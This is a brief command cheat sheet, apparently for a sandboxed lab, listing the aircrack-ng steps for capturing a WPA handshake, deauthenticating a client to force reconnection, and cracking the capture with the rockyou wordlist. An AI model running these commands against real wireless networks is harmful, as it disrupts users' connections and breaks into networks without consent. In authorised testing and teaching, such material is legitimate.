# WiFi (aircrack-ng suite) — steps 1-4 need a monitor-mode adapter in the sandbox
sudo airmon-ng check kill                       # stop interfering procs
sudo airmon-ng start wlan0                       # -> wlan0mon (monitor mode)
sudo airodump-ng wlan0mon                        # discover APs (note BSSID + channel)
sudo airodump-ng -c <ch> --bssid <AP_MAC> -w cap wlan0mon   # capture handshake
sudo aireplay-ng --deauth 5 -a <AP_MAC> -c <CLIENT_MAC> wlan0mon   # force reauth
aircrack-ng -w /usr/share/wordlists/rockyou.txt -b <AP_MAC> cap-01.cap   # crack (works anywhere)
# Real tools are airodump-ng / aireplay-ng / aircrack-ng — there is NO "airod".
